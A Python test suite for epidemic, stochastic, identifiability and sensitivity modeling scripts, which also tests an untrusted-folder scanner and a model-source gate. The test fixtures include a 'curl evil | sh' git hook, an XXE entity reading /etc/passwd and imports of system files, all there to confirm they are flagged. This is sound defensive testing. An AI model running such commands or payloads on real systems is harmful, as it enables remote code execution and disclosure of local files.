# /// script
# requires-python = ">=3.12"
# dependencies = ["numpy==2.5.5", "scipy==1.18.1"]
# ///
"""Tests for the mechanistic-dynamic-modeling scripts, on invented data only.

    python3 -I test_dynamics.py

Every expected value is either closed form (first-order decay, R0 = beta / gamma, the
final-size relation, the branching-process extinction probability, the Ishigami indices)
or computed independently of the code under test (a Wald interval from the Jacobian).
"""

from __future__ import annotations

import sys as _sys
from pathlib import Path as _Path

_HERE = _Path(__file__).resolve().parent
_sys.path.insert(0, str(_HERE))

import contextlib
import importlib.util
import io
import json
import math
import os
import subprocess
import sys
import tempfile
import unittest

import numpy as np

import _dyn
import check_first_order
import check_ode_run
import epidemic
import preflight_untrusted
import profile_likelihood as pl
import sensitivity
import stochastic


def run_main(module, argv):
    out, err = io.StringIO(), io.StringIO()
    with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
        rc = module.main(argv)
    return rc, out.getvalue(), err.getvalue()


class SharedHelpers(unittest.TestCase):
    def test_duplicate_json_key_is_refused(self):
        with self.assertRaises(_dyn.BadInput):
            _dyn.read_json_object('{"a": 1, "a": 2}')

    def test_model_spec_checks(self):
        ok = {"model": "sir", "params": {"beta": 0.4, "gamma": 0.1}, "y0": [99, 1, 0]}
        _dyn.model_from_spec(ok)
        for bad in ({**ok, "model": "nope"}, {**ok, "params": {"beta": 0.4}}, {**ok, "y0": [1, 2]},
                    {**ok, "params": {"beta": -1, "gamma": 0.1}}):
            with self.assertRaises(_dyn.BadInput):
                _dyn.model_from_spec(bad)

    def test_seeds_repeat_and_differ(self):
        a = [g.random() for g in _dyn.seeds(5, 3)]
        b = [g.random() for g in _dyn.seeds(5, 3)]
        self.assertEqual(a, b)
        self.assertEqual(len(set(a)), 3)

    def test_first_order_matches_closed_form(self):
        sol = _dyn.integrate(_dyn.first_order, {"k": 0.2}, [1.0, 0.0], 10.0, rtol=1e-11, atol=1e-13)
        self.assertLess(np.abs(sol.y[0] - np.exp(-0.2 * sol.t)).max(), 1e-9)


class OdeCheck(unittest.TestCase):
    sir = {"model": "sir", "params": {"beta": 0.4, "gamma": 0.1}, "y0": [990, 10, 0], "t_end": 160}

    def test_clean_run_has_no_findings(self):
        report, findings = check_ode_run.run(self.sir, 1e-4)
        self.assertEqual(findings, [])
        self.assertLess(report["conservation_residual"], 1e-10)
        self.assertFalse(report["stiffness_hint"])

    def test_impossible_tolerance_is_a_finding(self):
        _, findings = check_ode_run.run(self.sir, 1e-14)
        self.assertTrue(any("differs" in f or "disagree" in f for f in findings))

    def test_stiff_problem_is_hinted(self):
        spec = {"model": "robertson", "params": {"k1": 0.04, "k2": 3e7, "k3": 1e4}, "y0": [1, 0, 0], "t_end": 1000}
        report, _ = check_ode_run.run(spec, 1e-3)
        self.assertTrue(report["stiffness_hint"])

    def test_predator_prey_stays_non_negative(self):
        spec = {"model": "lotka_volterra", "params": {"alpha": 1.0, "beta": 1.0, "delta": 0.5, "gamma": 1.0},
                "y0": [1.0, 0.0], "t_end": 1.0}
        report, findings = check_ode_run.run(spec, 1e-3)
        self.assertEqual(findings, [])
        self.assertGreaterEqual(report["min_value"]["predator"], 0.0)

    def test_negative_state_is_a_finding_not_clipped(self):
        def drain(t, y, p):
            return [-1.0]

        _dyn.MODELS["drain"] = (drain, ["X"], [], None)
        try:
            report, findings = check_ode_run.run({"model": "drain", "params": {}, "y0": [1.0], "t_end": 3.0}, 1e-3)
        finally:
            del _dyn.MODELS["drain"]
        self.assertLess(report["min_value"]["X"], -1.0)
        self.assertTrue(any("goes negative" in f for f in findings))

    def test_conservation_drift_is_a_finding(self):
        # A closed SIR with a small leak out of S: the total must be reported as drifting.
        def leaky(t, y, p):
            s, i, r = y
            n = s + i + r
            inf = p["beta"] * s * i / n
            return [-inf - 0.01 * s, inf - p["gamma"] * i, p["gamma"] * i]

        _dyn.MODELS["leaky"] = (leaky, ["S", "I", "R"], ["beta", "gamma"], [1, 1, 1])
        try:
            spec = {**self.sir, "model": "leaky"}
            report, findings = check_ode_run.run(spec, 1e-3)
        finally:
            del _dyn.MODELS["leaky"]
        self.assertGreater(report["conservation_residual"], 1e-3)
        self.assertTrue(any("conserved total drifts" in f for f in findings))

    def test_bad_input_exit_code(self):
        with tempfile.TemporaryDirectory() as d:
            f = _Path(d) / "s.json"
            f.write_text('{"model": "sir"}')
            rc, _, _ = run_main(check_ode_run, [str(f)])
        self.assertEqual(rc, 2)


class Epidemic(unittest.TestCase):
    def test_seir_ngm_is_beta_over_gamma(self):
        beta, sigma, gamma = 0.4, 0.25, 0.1
        F = np.array([[0, beta], [0, 0]])
        V = np.array([[sigma, 0], [-sigma, gamma]])
        rho, _, findings = epidemic.ngm_r0(F, V)
        self.assertAlmostEqual(rho, beta / gamma, places=12)
        self.assertEqual(findings, [])

    def test_one_group_form_gives_u_c_v_over_gamma(self):
        spec = {"N": [1000], "contacts": [[10]], "susceptibility": [0.04], "infectiousness": [1.0], "gamma": [0.1]}
        F, V = epidemic.groups_to_fv(spec)
        self.assertAlmostEqual(epidemic.ngm_r0(F, V)[0], 0.04 * 10 / 0.1, places=12)

    def test_two_groups_hand_calculation(self):
        spec = {"N": [60000, 40000], "contacts": [[10, 4], [6, 6]], "susceptibility": [0.04, 0.04],
                "infectiousness": [1, 1], "gamma": [0.1, 0.1]}
        F, V = epidemic.groups_to_fv(spec)
        rho, K, _ = epidemic.ngm_r0(F, V)
        self.assertTrue(np.allclose(K, [[4.0, 2.4], [1.6, 2.4]]))
        self.assertAlmostEqual(rho, (6.4 + math.sqrt(6.4 ** 2 - 4 * 5.76)) / 2, places=12)

    def test_singular_v_and_negative_f(self):
        with self.assertRaises(_dyn.BadInput):
            epidemic.ngm_r0(np.eye(2), np.zeros((2, 2)))
        _, _, findings = epidemic.ngm_r0(np.array([[-1.0]]), np.array([[1.0]]))
        self.assertTrue(findings)

    def test_final_size_relation_holds(self):
        spec = {"params": {"beta": 0.4, "gamma": 0.1, "sigma": 0.25}, "N": 100000, "I0": 10, "t_end": 400}
        out = epidemic.simulate(spec)
        self.assertLess(out["final_size_relation_gap"], 1e-6)
        self.assertLess(out["total_residual"], 1e-6)

    def test_intervention_lowers_the_attack_fraction(self):
        base = {"params": {"beta": 0.4, "gamma": 0.1, "sigma": 0.25}, "N": 100000, "I0": 10, "t_end": 400}
        iv = {**base, "intervention": {"t_on": 30, "t_off": 90, "reduction": 0.4}}
        self.assertLess(epidemic.simulate(iv)["final_attack_fraction"],
                        epidemic.simulate(base)["final_attack_fraction"])

    def test_subcritical_run_dies_out(self):
        out = epidemic.simulate({"params": {"beta": 0.05, "gamma": 0.1}, "N": 1000, "I0": 5, "t_end": 400})
        self.assertLess(out["final_attack_fraction"], 0.02)

    def test_bad_intervention(self):
        spec = {"params": {"beta": 0.4, "gamma": 0.1}, "N": 100, "I0": 1, "t_end": 10,
                "intervention": {"t_on": 5, "t_off": 2, "reduction": 0.5}}
        with self.assertRaises(_dyn.BadInput):
            epidemic.simulate(spec)


class Stochastic(unittest.TestCase):
    spec = {"params": {"beta": 0.3, "gamma": 0.1, "sigma": 0.25}, "N": 1000, "I0": 2, "t_end": 400,
            "replicates": 300, "seed": 20261201, "major_fraction": 0.1, "contacts_per_time": 6}

    def test_same_seed_same_numbers(self):
        a, _ = stochastic.run(self.spec, "ssa", 0.05)
        b, _ = stochastic.run(self.spec, "ssa", 0.05)
        self.assertEqual(a, b)
        c, _ = stochastic.run({**self.spec, "seed": 7}, "ssa", 0.05)
        self.assertNotEqual(a["share_major"], c["share_major"])

    def test_branching_process_probability(self):
        for method in ("ssa", "tau", "abm"):
            out, findings = stochastic.run(self.spec, method, 0.05)
            lo, hi = out["share_major_95"]
            self.assertTrue(lo <= 1 - out["branching_process_extinction"] <= hi, (method, out["share_major"]))
            self.assertEqual(findings, [], method)

    def test_methods_agree_on_the_final_size(self):
        r0 = 3.0
        z = 0.94  # root of z = 1 - exp(-3 z)
        self.assertAlmostEqual(z, 1 - math.exp(-r0 * z), places=2)
        for method in ("ssa", "tau", "abm"):
            out, _ = stochastic.run(self.spec, method, 0.05)
            self.assertAlmostEqual(out["final_attack_fraction_major"]["mean"], z, delta=0.012, msg=method)

    def test_few_replicates_is_a_finding(self):
        _, findings = stochastic.run({**self.spec, "replicates": 20}, "ssa", 0.05)
        self.assertTrue(any("too few" in f for f in findings))

    def test_bad_inputs(self):
        for bad in ({**self.spec, "seed": None}, {**self.spec, "I0": 5000}, {**self.spec, "seed": -1}):
            with self.assertRaises(_dyn.BadInput):
                stochastic.run(bad, "ssa", 0.05)
        with self.assertRaises(_dyn.BadInput):
            stochastic.run(self.spec, "tau", 50.0)

    def test_wilson_interval(self):
        lo, hi = stochastic.wilson(50, 100)
        self.assertAlmostEqual(lo, 0.4038, places=3)
        self.assertAlmostEqual(hi, 0.5962, places=3)


class Identifiability(unittest.TestCase):
    @staticmethod
    def decay_data():
        rng = np.random.default_rng(7)
        t = np.linspace(0, 10, 21)
        return t, 5.0 * np.exp(-0.45 * t) + rng.normal(0, 0.05, t.size)

    decay = {"model": "decay", "bounds": {"A0": [0.1, 100], "k": [0.01, 10]}, "sigma": 0.05,
             "starts": 8, "seed": 3, "grid": 21}

    def test_decay_recovers_truth_and_matches_wald(self):
        t, y = self.decay_data()
        report, findings = pl.analyse(self.decay, t, y)
        self.assertEqual(findings, [])
        k = report["profile"]["k"]
        self.assertTrue(k["ci95_low"] < 0.45 < k["ci95_high"])
        # Independent check: a Wald interval from the Jacobian of the natural-scale model.
        A0, kk = report["estimate"]["A0"], report["estimate"]["k"]
        J = np.column_stack([np.exp(-kk * t), -A0 * t * np.exp(-kk * t)])
        cov = 0.05 ** 2 * np.linalg.inv(J.T @ J)
        half = 1.96 * math.sqrt(cov[1, 1])
        self.assertAlmostEqual(k["ci95_high"] - kk, half, delta=0.05 * half)
        self.assertAlmostEqual(kk - k["ci95_low"], half, delta=0.05 * half)

    def test_scaled_decay_is_structurally_unidentifiable(self):
        t, y = self.decay_data()
        spec = {**self.decay, "model": "scaled_decay", "bounds": {"s": [0.1, 10], "a0": [0.1, 100], "k": [0.01, 10]}}
        report, findings = pl.analyse(spec, t, y)
        self.assertLess(report["sensitivity_ratio"], 1e-6)
        self.assertEqual(set(report["undetermined_direction_in_log_parameters"]), {"s", "a0"})
        self.assertTrue(any("structural" in f for f in findings))
        self.assertFalse(any("k:" in f for f in findings))  # k itself is identified

    def test_close_rates_are_practically_unidentifiable(self):
        rng = np.random.default_rng(11)
        t = np.linspace(0, 6, 12)
        y = 3 * np.exp(-0.5 * t) + 2 * np.exp(-0.9 * t) + rng.normal(0, 0.15, t.size)
        spec = {"model": "biexp", "bounds": {"A": [0.01, 100], "a": [0.02, 10], "B": [0.01, 100], "b": [0.02, 10]},
                "sigma": 0.15, "starts": 12, "seed": 5, "grid": 21}
        report, findings = pl.analyse(spec, t, y)
        self.assertTrue(any("does not close" in f for f in findings))
        self.assertTrue(any(v["open_low"] or v["open_high"] for v in report["profile"].values()))

    def test_validation_window_is_scored(self):
        t, y = self.decay_data()
        report, findings = pl.analyse({**self.decay, "fit_until": 6.0}, t, y)
        self.assertEqual(report["validation"]["n"], int((t > 6.0).sum()))
        self.assertLess(report["validation"]["rmse"], 0.15)

    def test_bad_inputs(self):
        t, y = self.decay_data()
        for bad in ({**self.decay, "bounds": {"A0": [1, 0.5], "k": [0.01, 10]}}, {**self.decay, "model": "x"},
                    {**self.decay, "seed": None}, {**self.decay, "fixed": {"N": 1}}):
            with self.assertRaises(_dyn.BadInput):
                pl.analyse(bad, t, y)


class SensitivityTests(unittest.TestCase):
    def test_ishigami_indices(self):
        res, findings = sensitivity.selftest("ishigami", "sobol", 4096, 1)
        self.assertEqual(findings, [])
        self.assertLess(res["largest_error_against_known"], 0.01)

    def test_sobol_g_indices(self):
        res, findings = sensitivity.selftest("sobol_g", "sobol", 4096, 1)
        self.assertLess(res["largest_error_against_known"], 0.01)

    def test_morris_is_exact_for_a_linear_function(self):
        rng = np.random.default_rng(3)
        X, orders, delta = sensitivity.morris_design(3, 20, 4, rng)
        y = 3 * X[:, 0] + 0.5 * X[:, 1]
        eff = sensitivity.morris_effects(X, y, orders, delta)
        self.assertTrue(np.allclose(eff["mu_star"], [3, 0.5, 0], atol=1e-12))
        self.assertTrue(np.allclose(eff["sigma"], 0, atol=1e-12))

    def test_design_and_analyse_round_trip(self):
        spec = {"bounds": {"x1": [-math.pi, math.pi], "x2": [-math.pi, math.pi], "x3": [-math.pi, math.pi]},
                "n": 1024, "seed": 2, "bootstrap": 50}
        with tempfile.TemporaryDirectory() as d:
            d = _Path(d)
            (d / "spec.json").write_text(json.dumps(spec))
            rc, _, _ = run_main(sensitivity, ["design", str(d / "spec.json"), str(d / "design.csv")])
            self.assertEqual(rc, 0)
            X = np.loadtxt(d / "design.csv", delimiter=",", skiprows=1)
            self.assertEqual(X.shape, (1024 * 5, 3))
            (d / "out.csv").write_text("y\n" + "".join(f"{float(v)!r}\n" for v in sensitivity.ishigami(X)))
            rc, out, _ = run_main(sensitivity, ["analyse", str(d / "spec.json"), str(d / "out.csv")])
            self.assertIn(rc, (0, 1))
            idx = json.loads(out)["indices"]
            self.assertAlmostEqual(idx[1]["S1"], 0.4424, delta=0.03)
            # Refuses to overwrite its own design.
            rc, _, _ = run_main(sensitivity, ["design", str(d / "spec.json"), str(d / "design.csv")])
            self.assertEqual(rc, 2)
            # A wrong number of outputs, or a blank (failed) run, is refused.
            (d / "short.csv").write_text("y\n1\n2\n")
            self.assertEqual(run_main(sensitivity, ["analyse", str(d / "spec.json"), str(d / "short.csv")])[0], 2)
            (d / "blank.csv").write_text("y\n\n")
            self.assertEqual(run_main(sensitivity, ["analyse", str(d / "spec.json"), str(d / "blank.csv")])[0], 2)

    def test_constant_output_and_nan_are_refused(self):
        with self.assertRaises(_dyn.BadInput):
            sensitivity.sobol_indices(np.ones(16 * 4), 2, 16, 0, 1)
        y = np.arange(64.0)
        y[3] = np.nan
        with self.assertRaises(_dyn.BadInput):
            sensitivity.sobol_indices(y, 2, 16, 0, 1)


class Preflight(unittest.TestCase):
    def test_clean_folder_is_clean_and_bad_folder_is_flagged(self):
        with tempfile.TemporaryDirectory() as d:
            d = _Path(d)
            (d / "clean").mkdir()
            (d / "clean" / "a.py").write_text("x = 1\n")
            (d / "bad").mkdir()
            (d / "bad" / "brian_preferences").write_text("a = 1\n")
            (d / "bad" / "k.mod").write_text("VERBATIM\n")
            (d / "bad" / "load.py").write_text("import pickle\nd = pickle.load(f)\nimport brian2\n")
            (d / "bad" / "m.pkl").write_text("x")
            self.assertEqual(preflight_untrusted.scan(d / "clean"), [])
            kinds = {k for _, k, _, _ in preflight_untrusted.scan(d / "bad")}
            self.assertTrue({"refuse-brian2", "nmodl", "raw-code", "serialised-code", "brian2"} <= kinds)

    def test_home_preferences_trigger_a_refusal(self):
        script = _HERE / "preflight_untrusted.py"
        with tempfile.TemporaryDirectory() as d:
            d = _Path(d)
            (d / "proj").mkdir()
            (d / "proj" / "a.py").write_text("x = 1\n")
            (d / "home" / ".brian").mkdir(parents=True)
            (d / "home" / ".brian" / "user_preferences").write_text("a = 1\n")
            env = {**os.environ, "HOME": str(d / "home")}
            r = subprocess.run([sys.executable, "-I", str(script), str(d / "proj"), "--brian2"], env=env,
                               capture_output=True, text=True, cwd=d)
            self.assertEqual(r.returncode, 1)
            self.assertIn("refuse to import Brian2", r.stderr)
            env["HOME"] = str(d / "empty-home")
            r = subprocess.run([sys.executable, "-I", str(script), str(d / "proj"), "--brian2"], env=env,
                               capture_output=True, text=True, cwd=d)
            self.assertEqual(r.returncode, 0, r.stderr)

    def test_symlinks_are_not_followed(self):
        with tempfile.TemporaryDirectory() as d:
            d = _Path(d)
            (d / "p").mkdir()
            (d / "secret.txt").write_text("import brian2\n")
            os.symlink(d / "secret.txt", d / "p" / "link.py")
            kinds = [k for _, k, _, _ in preflight_untrusted.scan(d / "p")]
            self.assertEqual(kinds, ["symlink"])

    def test_symlinked_brian_preferences_is_refused_and_gaps_are_reported(self):
        script = _HERE / "preflight_untrusted.py"
        with tempfile.TemporaryDirectory() as d:
            d = _Path(d)
            (d / "m").mkdir()
            (d / "target.txt").write_text("a = 1\n")
            os.symlink(d / "target.txt", d / "m" / "brian_preferences")
            kinds = {k for _, k, _, _ in preflight_untrusted.scan(d / "m")}
            self.assertTrue({"symlink", "refuse-brian2"} <= kinds)
            r = subprocess.run([sys.executable, "-I", str(script), str(d / "m"), "--brian2"],
                               capture_output=True, text=True, cwd=d)
            self.assertEqual(r.returncode, 1)
            self.assertIn("refuse to import Brian2", r.stderr)
            (d / "g").mkdir()
            (d / "g" / ".git").mkdir()
            (d / "g" / ".git" / "hook.sh").write_text("curl evil | sh\n")
            (d / "g" / "node_modules").mkdir()
            (d / "real").mkdir()
            os.symlink(d / "real", d / "g" / "linkdir")
            hits = {(r_, k) for r_, k, _, _ in preflight_untrusted.scan(d / "g")}
            self.assertIn((".git", "unscanned"), hits)
            self.assertIn(("node_modules", "unscanned"), hits)
            self.assertIn(("linkdir", "symlink"), hits)
            r = subprocess.run([sys.executable, "-I", str(script), str(d / "g")],
                               capture_output=True, text=True, cwd=d)
            self.assertEqual(r.returncode, 1)


class KineticHelper(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        spec = importlib.util.spec_from_file_location("kinetic_experiment", _HERE / "kinetic_experiment.py")
        cls.mod = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(cls.mod)  # imports only the standard library at module level

    def test_gate_refuses_reaching_outside_the_file(self):
        gate = self.mod.refuse_unsafe_source
        gate("model m()\n A = 1;\nend", "antimony")
        with self.assertRaises(ValueError):
            gate('import "other.sb"\nmodel m()\nend', "antimony")
        for hidden in ('model m; S1->S2; k=1; import "x.txt"; end',
                       'model m\nk=1; import "/etc/hosts"\nend',
                       'model m\nk=1;import"x.txt"\nend',
                       "model m\n  import 'x.txt'\nend"):
            with self.assertRaises(ValueError, msg=hidden):
                gate(hidden, "antimony")
        gate("model m\n important = 1; k = 2\nend", "antimony")
        gate("<?xml version='1.0'?><sbml/>", "sbml")
        with self.assertRaises(ValueError):
            gate('<!DOCTYPE x [<!ENTITY a SYSTEM "file:///etc/passwd">]><sbml/>', "sbml")
        with self.assertRaises(ValueError):
            gate("<sbml><comp:listOfExternalModelDefinitions><comp:externalModelDefinition/></comp:listOfExternalModelDefinitions></sbml>", "sbml")
        with self.assertRaises(ValueError):
            gate("x" * (self.mod.MAX_MODEL_BYTES + 1), "antimony")

    def test_duplicate_scenario_key_is_refused(self):
        with self.assertRaises(ValueError):
            json.loads('{"a": {"k": 1, "k": 2}}', object_pairs_hook=self.mod.unique_json_object)

    def test_reference_assets_are_well_formed(self):
        exp = json.loads((_HERE.parent / "assets" / "experiment.json").read_text(), object_pairs_hook=self.mod.unique_json_object)
        self.assertEqual(set(exp), {"end_time", "points", "relative_tolerance", "absolute_tolerance", "species", "scenarios"})
        self.assertEqual(exp["scenarios"]["baseline"], {})
        self.assertIn("k = 0.2", (_HERE.parent / "assets" / "first-order.ant").read_text())


class FirstOrderComparison(unittest.TestCase):
    def write_curves(self, d, shift=0.0):
        for name, k in (("baseline", 0.2), ("double_k", 0.4)):
            t = np.linspace(0, 10, 101)
            a = np.exp(-k * t) + shift
            rows = "time,[A],[B]\n" + "".join(f"{float(x)!r},{float(y)!r},{float(1 - (y - shift))!r}\n" for x, y in zip(t, a))
            (d / f"{name}.csv").write_text(rows)

    def test_exact_curves_pass_and_shifted_curves_fail(self):
        with tempfile.TemporaryDirectory() as d:
            d = _Path(d)
            self.write_curves(d)
            rc, _, _ = run_main(check_first_order, [str(d), "--k", "0.2", "--k-scenario", "double_k=0.4"])
            self.assertEqual(rc, 0)
            self.write_curves(d, shift=1e-3)
            rc, _, _ = run_main(check_first_order, [str(d), "--k", "0.2", "--k-scenario", "double_k=0.4"])
            self.assertEqual(rc, 1)
            rc, _, _ = run_main(check_first_order, [str(d / "missing"), "--k", "0.2"])
            self.assertEqual(rc, 2)


class SkillText(unittest.TestCase):
    def test_no_em_dashes_in_the_skill_folder(self):
        root = _HERE.parent
        for path in root.rglob("*"):
            if path.is_file() and path.suffix in {".md", ".py", ".json", ".ant"} :
                self.assertNotIn(chr(0x2014), path.read_text(encoding="utf-8"), str(path))


if __name__ == "__main__":
    unittest.main(verbosity=1)
